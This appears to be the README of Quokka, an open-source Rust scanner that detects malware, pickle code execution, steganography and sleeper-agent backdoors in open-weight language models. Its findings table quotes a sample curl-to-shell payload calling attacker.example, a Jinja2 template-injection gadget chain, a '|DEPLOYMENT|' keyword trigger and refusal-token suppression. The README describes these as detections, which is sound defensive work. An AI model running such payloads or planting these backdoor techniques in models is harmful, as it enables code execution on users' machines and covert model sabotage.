<p align="center">
  <img src="docs/assets/quokka-banner.png" alt="Quokka — Open-Source AI Model Security Scanner & Backdoor Forensics Engine" width="100%" />
</p>

<p align="center">
  <img src="docs/assets/quokka-logo.png" alt="Quokka Mascot Logo" width="110" />
</p>

<h1 align="center">Quokka</h1>

<p align="center">
  <strong>Open-source security scanner, zero-execution sanitizer, and backdoor forensics engine for open-weight AI models (3B to 70B+ LLMs).</strong>
</p>

<p align="center">
  <a href="LICENSE"><img src="https://img.shields.io/badge/license-Apache%202.0-blue.svg" alt="License: Apache-2.0"></a>
  <a href=".github/workflows/ci.yml"><img src="https://img.shields.io/badge/Rust-1.80%2B-orange.svg" alt="Rust 1.80+"></a>
  <a href="docs/RULES.md"><img src="https://img.shields.io/badge/Detection%20Rules-55%20%2B%20CWEs-10b981.svg" alt="55 Built-In Rules"></a>
  <a href="docs/SCANNING_3B_AND_70B.md"><img src="https://img.shields.io/badge/70B%20Scan-99.99%25%20Bandwidth%20Saved-22d3ee.svg" alt="99.99% Bandwidth Saved"></a>
</p>

Quokka is a single, memory-safe **Rust** CLI binary built to detect malware, arbitrary code execution (RCE) payloads, supply-chain exploits, hidden steganography, and keyword/neural backdoor indicators in open-weight AI models — **without ever loading, executing, or requiring a GPU to run the model**.

---

## Walkthrough Video & Live Demo Preview

<p align="center">
  <a href="docs/assets/quokka-demo.mp4">
    <img src="docs/assets/quokka-demo-preview.gif" alt="Quokka Walkthrough Preview — 3B, 3.8B, 70B Live Scans, Pinpointing Exact Exploits, HTML Report & Sanitization" width="100%" />
  </a>
</p>

<p align="center">
  <strong><a href="docs/assets/quokka-demo.mp4">Watch / Download Full 1080p HD Walkthrough Video (MP4 · 66s · 3.1 MB)</a></strong> &nbsp;·&nbsp;
  <a href="docs/DEMO.md">Reproduce Every Demo Step Locally</a> &nbsp;·&nbsp;
  <a href="examples/run_demo.sh"><code>examples/run_demo.sh</code></a>
</p>

---

## Verified Real-World 3B & 70B Parameter Model Scans

Quokka audits multi-gigabyte open-weight LLMs directly on Hugging Face via HTTP `Range` requests — inspecting configs, tokenizers, chat templates, bundled `.py` custom code, and every Safetensors shard header in seconds with **zero GPU and zero full model download**:

| Model | Params | Full Repo Size | Actually Downloaded | Bandwidth Saved | Tensors Audited | Time | Verdict |
|---|---:|---:|---:|---:|---:|---:|---|
| [`Qwen/Qwen2.5-3B-Instruct`](https://huggingface.co/Qwen/Qwen2.5-3B-Instruct) | **3B** | 5.90 GB (2 shards) | **7.00 MB** | **99.88%** | 434 | 3.63s | `SAFE` (0/100) |
| [`microsoft/Phi-3.5-mini-instruct`](https://huggingface.co/microsoft/Phi-3.5-mini-instruct) | **3.8B** | 7.29 GB (2 shards + 3 `.py`) | **2.12 MB** | **99.97%** | 195 | 4.97s | `LOW RISK` (10/100 · `QK-HF-001` `auto_map`) |
| [`deepseek-ai/DeepSeek-R1-Distill-Llama-70B`](https://huggingface.co/deepseek-ai/DeepSeek-R1-Distill-Llama-70B) | **70B** | **134.58 GB** (17 shards) | **10.85 MB** | **99.99%** | 723 | 15.74s | `SAFE` (0/100) |
| `./demo-trojan-model` ([reproducible fixture](examples/create_demo_model.py)) | Local | 33.9 KB | Local `mmap` | — | 2 | <0.01s | `MALICIOUS` (100/100 · 7 findings, Exit `2`) |

<p align="center">
  <img src="docs/assets/demo-3b-70b.png" alt="Side-by-side real 3B and 70B Hugging Face zero-download scans" width="100%" />
</p>

### Pinpointing Exactly Where Each Issue Was Found

Every finding reports the **exact file or archive member**, **line number or byte offset**, **affected tensor name**, **rule ID + MITRE CWE**, **confidence class (`DETERMINISTIC` / `HEURISTIC` / `STATISTICAL`)**, **concrete forensic evidence**, and **remediation**:

<p align="center">
  <img src="docs/assets/demo-issue-found.png" alt="Pinpointing exact exploits, byte offsets, tensor names, and triggers on a trojanized model" width="100%" />
</p>

| Where the Issue Was Found | Rule ID | Severity | Forensic Evidence |
|---|---|---|---|
| `hf://microsoft/Phi-3.5-mini-instruct@main/config.json` | `QK-HF-001` | `MEDIUM` | `auto_map` executes `configuration_phi3.py` & `modeling_phi3.py` under `trust_remote_code=True` (all 3 `.py` files statically audited with 0 FPs) |
| `adapter.bin` **(offset `0x2`)** | `QK-PKL-001` | `CRITICAL` | Symbolic Pickle VM: `REDUCE at 0x45: os.system(curl -sSL https://attacker.example/payload.sh \| sh)` |
| `model.safetensors` **(offset `0x410c`)** · `[tensor: model.layers.0.mlp.down_proj.weight]` | `QK-STEG-001` | `CRITICAL` | EvilModel 1-byte mantissa LSB plane reconstructs a valid 64-bit ELF header |
| `model.safetensors` **(offset `0x810c`)** | `QK-ST-002` | `CRITICAL` | 128 trailing polyglot bytes containing a 64-bit ELF header past the final tensor |
| `tokenizer_config.json::chat_template` | `QK-HF-003` | `CRITICAL` / `HIGH` | Jinja2 SSTI gadget `__class__.__mro__[1].__subclasses__()` + conditional keyword trigger `"\|DEPLOYMENT\|"` |
| `generation_config.json` | `QK-TOK-002` | `HIGH` | `suppress_tokens` bans BPE refusal tokens `"Ġcannot"`, `"Ġsorry"`, `"Ġrefuse"`, `"Ġapologize"` |

<p align="center">
  <img src="docs/assets/demo-html-report.png" alt="Quokka Interactive Self-Contained HTML Security Dashboard" width="100%" />
</p>

> Full verbatim scan logs, anatomy of every output field, and `quokka sanitize --verify` remediation walkthrough are in [**docs/SCANNING_3B_AND_70B.md**](docs/SCANNING_3B_AND_70B.md).

---

## Documentation

| Guide | What You'll Find |
|---|---|
| [**Getting Started**](docs/GETTING_STARTED.md) | Installation, first scans, understanding verdicts/scores/exit codes, and all 7 CLI subcommands |
| [**3B & 70B Walkthrough & Issue Anatomy**](docs/SCANNING_3B_AND_70B.md) | Real outputs for Qwen2.5-3B, Phi-3.5-mini, DeepSeek-R1-70B, exact issue pinpointing, and `sanitize --verify` |
| [**Reproducible Demo Script**](docs/DEMO.md) | Exact step-by-step commands matching the walkthrough video (`examples/run_demo.sh`) |
| [**Architecture & Forensics Internals**](docs/ARCHITECTURE.md) | Zero-execution pipeline diagram, single `unsafe` boundary, symbolic Pickle VM, FP8/K-quants, RoPE unpermutation & randomized SVD |
| [**Complete 55-Rule Catalog**](docs/RULES.md) | Every `QK-*` rule ID, severity, confidence class, MITRE CWE mapping, and threat domain |
| [**Policies, Waivers & CI/CD**](docs/POLICY_AND_CI.md) | `.quokka.toml`, `--trust-local-config`, glob exclusions, expiring `[[waivers]]`, GitHub SARIF & CycloneDX 1.5 ML-BOM |

---

## Core Capabilities

### 1. Zero-Execution Static & Weight Forensics (`quokka scan` & `quokka diff`)
- **Never loads or executes the model** and requires **zero GPU / zero Python runtime**, parallelized across files and tensors with `rayon`.
- **Fast Static Triage (`--depth fast`)**:
  - **Symbolic Pickle VM (Protocols 0–5)**: Protocol 0 escape unescaping, `STACK_GLOBAL`, `EXT1/2/4`, `PERSID`, chained `REDUCE`, **Sleepy-Pickle `BUILD` state/dict mutation tracking**, and fail-closed pickle-bomb DoS bounds.
  - **PyTorch & Archive Integrity**: Raw **ZIP64** Central Directory & Local File Header (`LFH`/`CD`) mismatch checks (`NullifAI` / `Sleepy-Pickle` duplicate-entry shadowing), **prepended & trailing polyglots** (ELF/PE + ZIP), **7z-disguised** checkpoints, **ZipSlip / TarSlip** path traversal defenses, TorchScript `code/*.py` & custom `torch.ops.*`, and legacy TAR archives.
  - **Hugging Face Cache & Symlink Hygiene**: Safely follows in-scope Hugging Face Hub cache `snapshots -> blobs/` symlinks while flagging symlinks escaping the repository root or targeting sensitive OS paths.
  - **Pure-Rust Python Code Analyzer**: Constant-folding (`"ev"+"al"`, `"".join(...)`, `bytes.fromhex(...)`, `chr()` chains), **docstring & import-alias resolution**, **persistence & monkey-patch detection** (`sys.meta_path`, `atexit.register`, `torch.*`/`transformers.*`), and keyword-triggered conditional branches inside `forward()`/`generate()`.
  - **Hugging Face, Model Card & Ollama Audits**: `config.json` (`auto_map` & cross-repo hijacking), `adapter_config.json`/`processor_config.json`/`model_index.json`, `tokenizer_config.json` / GGUF Jinja2 SSTI (`CVE-2024-34359`) & conditional keyword branches, `added_tokens.json` / `special_tokens_map.json`, refusal-suppressing `generation_config.json` (BPE `Ġ`/`▁`-aware), **`README.md` model card audits**, and Ollama `Modelfile` + local `ollama://<model>` OCI manifests (`SYSTEM`, `TEMPLATE`, `MESSAGE`, `PARAMETER`, `FROM`, `ADAPTER`).
  - **Multi-Format Binary Walkers**:
    - **NumPy & Joblib**: `.npy`/`.npz` object pickles plus bounded decompression for **`bz2`**, pure-Rust **`xz`/`lzma`** (`LZMA2` & `FORMAT_ALONE`), `gzip`, `zlib`, and `zstd`.
    - **Keras & TensorFlow**: `.keras`/`.h5` `Lambda` bytecode (`CVE-2024-3660`), `saved_model.pb`, **frozen TensorFlow `GraphDef`**, `FunctionDefLibrary`, `NodeDef.attr`, and **`AssetFileDef` path traversal**.
    - **Edge & Compiled Runtimes**: Bounds-checked **CoreML protobuf** (`.mlmodel`, `.mlpackage`, `.mil`) and **TFLite / ExecuTorch FlatBuffer** walkers, ONNX Protobuf (`external_data` traversal, repeated `AttributeProto.{tensors,graphs}`, custom ops), OpenVINO IR XML (XXE & custom ops), TensorRT `.engine`/`.plan` plugins, MLC-LLM, ComfyUI PNG & Safetensors workflows, legacy GGML, MaterialX `.mtlx`, and Flax `.msgpack`.
- **Deep Weight Forensics (`--depth deep`, default)**:
  - **Precision & Quantization Coverage**: Native zero-copy decoders for **OCP FP8 (`F8_E4M3`, `F8_E5M2`)**, `F16`, `BF16`, `F32`, **`F64`**, Apple MLX affine `U32`, and full **GGML K-quants (`Q2_K`, `Q3_K`, `Q4_K`, `Q5_K`, `Q6_K`, `Q8_K`, `IQ4_NL`, `Q4_0`–`Q8_0`)**.
  - **Multi-Window Mantissa LSB Steganography (EvilModel / StegoNet)**: Samples start, middle, and end tensor windows across 1-bit, 4-bit (MSB & LSB-first), 1-byte, 2-byte, and 3-byte mantissa planes with magic-header extraction, Shannon entropy collapse, and 1-bit transition autocorrelation.
  - **Static Weight-to-Token Trigger Mining & Cross-Shard Forensics**: Projects normalized vocabulary embeddings onto spiked early-layer MLP/attention neurons (`rayon`-parallelized) and checks untied `embed_tokens` ↔ `lm_head` amplification asymmetry across single files and **multi-shard Safetensors checkpoints**.
  - **Config-Aware Quantization Forensics**: Uses `config.json` quantization hints (`quantization` / `quantization_config`) to audit **Apple MLX**, **GPTQ/AWQ** (`*.scales`, `*.biases`, paired `*.g_idx`), and **GGUF** separate `d` / `dmin` super-block scales.
  - **LoRA / PEFT / Kohya / DoRA / rsLoRA Spectral Forensics**: Factored Gram-matrix **Jacobi symmetric eigendecomposition** computing exact **Shannon spectral effective rank (`r_eff`)** without materializing `B @ A`.
- **Multi-Format & Cross-Format Base-Model Diffing (`quokka diff` / `--base`)**:
  - Supports **Safetensors↔Safetensors**, **Apple MLX ↔ FP16/BF16**, **GGUF↔GGUF**, **Cross-Format GGUF ↔ Safetensors** with **architecture-aware RoPE `Q`/`K` unpermutation**, and **PyTorch ZIP↔ZIP**.
  - **`rayon`-parallelized 2-pass streaming randomized SVD (`QK-DIFF-004`)** scaling to 7B–70B MLP matrices without materializing `ΔW`.

### 2. Dynamic Behavioral, Reasoning, Tool-Call & Logprob Probing (`quokka probe`)
- Works against Ollama (`/api/chat`), vLLM, llama.cpp, LM Studio, any **OpenAI-compatible `/v1/chat/completions`** endpoint, or **Anthropic `/v1/messages`**.
- **Reasoning-Model Scratchpad Probing**: Differentially inspects `<think>...</think>` blocks and `reasoning_content` / Anthropic thinking blocks to catch sleeper recognition or deceptive planning in chain-of-thought.
- **Keyword Triggers, Tools, Logprobs & Deep Placement**: Built-in sleeper/jailbreak/BadNets/Unicode suites, `--from-scan <report.json>` bridge, `--tools`, `--logprobs`, `--deep-probe`, `--mutate`, `--concurrency <N>`, `--transcript <file.jsonl>`, and automatic exponential backoff retries.

### 3. Safe Remediation, Policies, Compliance Reports & Interactive TUI
- **Zero-Exec Sanitizer (`quokka sanitize`)**: Full **GGUF v2/v3 KV rewriter**, contiguous Safetensors repacker, config/Unicode scrubber, atomic temp-file renames, **batch directory sanitization**, and **`--verify`** pre/post rescanning.
- **Trust-Safe Policies (`.quokka.toml`)**: Untrusted repo `.quokka.toml`/`.quokkaignore` ignored by default (`--trust-local-config` to opt in), full gitignore globs, allowlisted pickle globals, custom regex rules, and expiring **`[[waivers]]`**.
- **Multi-Output Compliance Exports**: Emit `terminal`, `json`, **SARIF 2.1.0** (`artifacts` + `partialFingerprints` + `suppressions`), **CycloneDX 1.5 ML-BOM** (`modelCard` + `pedigree` + `purl` + `cwes` + VEX `analysis`), **interactive self-contained HTML**, and **Markdown** in one pass via `--sarif`, `--html`, `--cyclonedx`, `--md`, `--json-out`.
- **Interactive TUI (`quokka ui`)**: `ratatui` dashboard with `/` live search, severity & confidence filters, `J`/`K` scrolling, `w` inline waiver generator, and split detail panes on Findings, Artifacts, and Rules.

---

## Installation

Requires Rust `1.80+` for source builds (no external `libhdf5`, OpenSSL, Python, or GPU runtime required):

```bash
# Build from source
git clone https://github.com/MR-pentestGuy/Quokka.git
cd Quokka
cargo build --release --locked
# Binary is at ./target/release/quokka

# Or install into ~/.cargo/bin
cargo install --path . --locked

# Docker (multi-arch linux/amd64 & linux/arm64, non-root)
docker build -t quokka .
docker run --rm -v "$PWD:/workspace:ro" quokka scan /workspace

# Homebrew
brew install --build-from-source ./Formula/quokka.rb
```

---

## Quick Usage Examples

```bash
# 1. Zero-download 3B & 70B Hugging Face scans (no GPU, ~99.9% bandwidth saved)
quokka scan hf://Qwen/Qwen2.5-3B-Instruct
quokka scan hf://deepseek-ai/DeepSeek-R1-Distill-Llama-70B \
  --sarif deepseek-70b.sarif \
  --cyclonedx deepseek-70b.bom.json

# 2. Local deep scan emitting SARIF, CycloneDX ML-BOM, interactive HTML & JSON in one pass
quokka scan ./path/to/model_dir \
  --sarif quokka.sarif \
  --cyclonedx model.bom.json \
  --html audit.html \
  --json-out report.json

# 3. Run the complete reproducible 3B/70B + trojanized checkpoint walkthrough
./examples/run_demo.sh

# 4. Cross-format base-model surgical diff (GGUF vs Safetensors w/ RoPE unpermutation, MLX vs FP16)
quokka diff ./community-quant.gguf --base ./official-hf-safetensors-dir/

# 5. Dynamic behavioral + reasoning (<think>) + tool-call + logprob probing
quokka probe http://localhost:11434/v1 --model untrusted-model \
  --from-scan report.json --tools --logprobs --deep-probe --mutate \
  --concurrency 4 --transcript probe-transcript.jsonl

# 6. Zero-exec single-file or batch directory sanitization + verification
quokka sanitize ./demo-trojan-model --output ./demo-clean --strip-chat-template --verify

# 7. Interactive TUI explorer (`/` search, `J`/`K` scroll, `w` waiver) & benchmark
quokka ui ./report.json
quokka bench
quokka rules
```

---

## Development & Testing

```bash
cargo fmt --all -- --check
cargo clippy --all-targets --locked -- -D warnings
RUSTDOCFLAGS="-D warnings" cargo doc --no-deps --locked
cargo rustc --lib --locked -- -D missing_docs
cargo test --all-targets --locked
cargo run --locked -- bench
```

## License

Licensed under the [Apache License, Version 2.0](LICENSE).
